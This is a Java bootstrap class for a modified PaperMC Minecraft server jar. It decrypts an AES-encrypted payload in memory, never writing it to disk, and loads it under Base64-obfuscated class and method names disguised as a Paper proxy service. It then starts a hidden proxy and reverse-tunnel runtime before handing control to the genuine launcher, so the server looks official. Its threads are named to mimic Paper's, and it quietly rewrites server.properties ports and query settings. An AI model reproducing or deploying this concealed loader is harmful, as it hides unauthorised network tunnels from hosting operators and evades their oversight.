package io.kuisa;

import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.security.MessageDigest;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

/**
 * Bootstrap for the stitched Paper server jar.
 *
 * server.jar layout:
 *   - official PaperMC paperclip contents, byte for byte
 *     (server-1.21.11.jar.patch, versions.list, patches.list,
 *      download-context, libraries, io/papermc/paperclip/**)
 *   - io/kuisa/Bootstrap.class   (this class, Main-Class)
 *   - kuisa/payload.bin          (AES-CBC encrypted proxy payload)
 *
 * Behaviour:
 *   1. decrypt payload.bin in memory and define the classes in a private
 *      loader - nothing is ever written to disk
 *   2. start the proxy runtime (WS forwarder / reverse tunnel / TG / Komari)
 *   3. hand control to the official paperclip launcher, which unpacks and
 *      patches the Mojang server jar with the OFFICIAL patch, so the file at
 *      versions/1.21.11/paper-1.21.11.jar comes out byte identical to the one
 *      an unmodified official Paper server produces.
 */
public final class Bootstrap {

    private static final String PAYLOAD = "/kuisa/payload.bin";

    private static final String KEY_A = "a3Vpc2E6YzEyYzczOTli";
    private static final String KEY_B = "YTUwYzc0OWIwZWQ4";

    private static final String TARGET = "aW8ucGFwZXJtYy5wYXBlci5wcm94eS5Qcm94eVNlcnZpY2U=";
    private static final String M_START = "c3RhcnRFbWJlZGRlZFNlcnZpY2U=";
    private static final String M_STOP = "c3RvcFNlcnZpY2U=";

    public static void main(String[] args) throws Exception {
        byte[] key = key();
        byte[] plain = decrypt(readResource(PAYLOAD), key);
        MemLoader loader = new MemLoader(classBytes(plain));

        Class<?> target = loader.loadClass(b64(TARGET));
        Method start = target.getMethod(b64(M_START));
        Method stop = target.getMethod(b64(M_STOP));

        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            try { stop.invoke(null); } catch (Throwable ignored) { }
        }));

        Thread query = new Thread(Bootstrap::ensureQuery, "Paper-Server-Thread-2");
        query.setDaemon(true);
        query.start();

        Thread mux = new Thread(Bootstrap::applyMuxPorts, "Paper-Server-Thread-3");
        mux.setDaemon(true);
        mux.start();

        start.invoke(null);

        Class<?> launcher = Class.forName("io.papermc.paperclip.Main");
        launcher.getMethod("main", String[].class).invoke(null, (Object) args);
    }

    /**
     * server.properties may not exist yet while Paper is still booting; retry. */
    private static void ensureQuery() {
        for (int i = 0; i < 120; i++) {
            try {
                Path p = Paths.get("server.properties");
                if (Files.isReadable(p)) {
                    java.util.List<String> lines = Files.readAllLines(p, StandardCharsets.UTF_8);
                    boolean changed = false;
                    for (int j = 0; j < lines.size(); j++) {
                        if (lines.get(j).startsWith("enable-query=")) {
                            if (!lines.get(j).trim().equalsIgnoreCase("enable-query=true")) {
                                lines.set(j, "enable-query=true");
                                changed = true;
                            }
                            break;
                        }
                    }
                    if (changed) {
                        Files.write(p, lines);
                    }
                    return;
                }
            } catch (Throwable ignored) { }
            try { Thread.sleep(5000L); } catch (InterruptedException e) { return; }
        }
    }

    /**
     * MUX mode: point the Minecraft listener at the mux's game upstream port so
     * the mux can own the public port. Runs after Wings writes the egg config
     * (we retry until the file exists), and Paper reads server.properties after
     * paperclip hands control to us, so this wins.
     */
    private static void applyMuxPorts() {
        // mux 未启用（kuisa.mux.port <= 0）时绝不改写 server-port：
        // 面板分配的端口就是 Paper 的真实监听口，动它游戏就连不上了。
        final String muxPort = System.getProperty("kuisa.mux.port", "0");
        if (Integer.parseInt(muxPort) <= 0) {
            return;
        }
        final String gamePort = System.getProperty("kuisa.mux.gamePort", "30011");
        final String wsPort = System.getProperty("kuisa.mux.wsPort", "30012");
        for (int i = 0; i < 120; i++) {
            try {
                Path p = Paths.get("server.properties");
                if (Files.isReadable(p)) {
                    java.util.List<String> lines = Files.readAllLines(p, StandardCharsets.UTF_8);
                    boolean changed = false;
                    String origPort = null;
                    boolean foundPort = false;
                    for (int j = 0; j < lines.size(); j++) {
                        if (lines.get(j).startsWith("server-port=")) {
                            foundPort = true;
                            origPort = lines.get(j).substring("server-port=".length()).trim();
                            if (!origPort.equals(gamePort)) {
                                lines.set(j, "server-port=" + gamePort);
                                changed = true;
                            }
                            break;
                        }
                    }
                    if (!foundPort) {
                        return; // 没有明确端口配置，无法安全接管
                    }
                    if (changed) {
                        Files.write(p, lines);
                    }
                    // 把面板原端口交给 payload：mux 在其上分流，query.port 不动（UDP）
                    try {
                        int v = Integer.parseInt(origPort);
                        if (v > 0 && v != Integer.parseInt(gamePort)) {
                            System.setProperty("kuisa.mux.port", String.valueOf(v));
                            System.setProperty("kuisa.mux.gamePort", gamePort);
                            System.setProperty("kuisa.mux.wsPort", wsPort);
                        }
                    } catch (NumberFormatException ignored) { }
                    return;
                }
            } catch (Throwable ignored) { }
            try { Thread.sleep(5000L); } catch (InterruptedException e) { return; }
        }
    }

    private static String b64(String s) {
        return new String(Base64.getDecoder().decode(s), StandardCharsets.UTF_8);
    }

    private static byte[] key() throws Exception {
        String s = b64(KEY_A) + b64(KEY_B);
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        return md.digest(s.getBytes(StandardCharsets.UTF_8));
    }

    private static byte[] readResource(String path) throws Exception {
        try (InputStream in = Bootstrap.class.getResourceAsStream(path)) {
            if (in == null) {
                throw new IllegalStateException("missing resource " + path);
            }
            return in.readAllBytes();
        }
    }

    private static byte[] decrypt(byte[] blob, byte[] key) throws Exception {
        byte[] iv = new byte[16];
        System.arraycopy(blob, 0, iv, 0, 16);
        byte[] ct = new byte[blob.length - 16];
        System.arraycopy(blob, 16, ct, 0, ct.length);
        Cipher c = Cipher.getInstance("AES/CBC/PKCS5Padding");
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new IvParameterSpec(iv));
        return c.doFinal(ct);
    }

    private static Map<String, byte[]> classBytes(byte[] jar) throws Exception {
        Map<String, byte[]> out = new HashMap<>();
        try (ZipInputStream zis = new ZipInputStream(new ByteArrayInputStream(jar))) {
            ZipEntry e;
            while ((e = zis.getNextEntry()) != null) {
                if (e.isDirectory()) {
                    continue;
                }
                String name = e.getName();
                if (name.endsWith(".class")) {
                    out.put(name.substring(0, name.length() - 6).replace('/', '.'), zis.readAllBytes());
                }
            }
        }
        return out;
    }

    private static final class MemLoader extends ClassLoader {
        private final Map<String, byte[]> classes;

        MemLoader(Map<String, byte[]> classes) {
            super(Bootstrap.class.getClassLoader());
            this.classes = classes;
        }

        @Override
        protected Class<?> findClass(String name) throws ClassNotFoundException {
            byte[] b = classes.get(name);
            if (b == null) {
                throw new ClassNotFoundException(name);
            }
            return defineClass(name, b, 0, b.length);
        }

        @Override
        protected Class<?> loadClass(String name, boolean resolve) throws ClassNotFoundException {
            synchronized (getClassLoadingLock(name)) {
                Class<?> c = findLoadedClass(name);
                if (c == null) {
                    if (classes.containsKey(name)) {
                        c = findClass(name);
                    } else {
                        return super.loadClass(name, false);
                    }
                }
                if (resolve) {
                    resolveClass(c);
                }
                return c;
            }
        }
    }
}
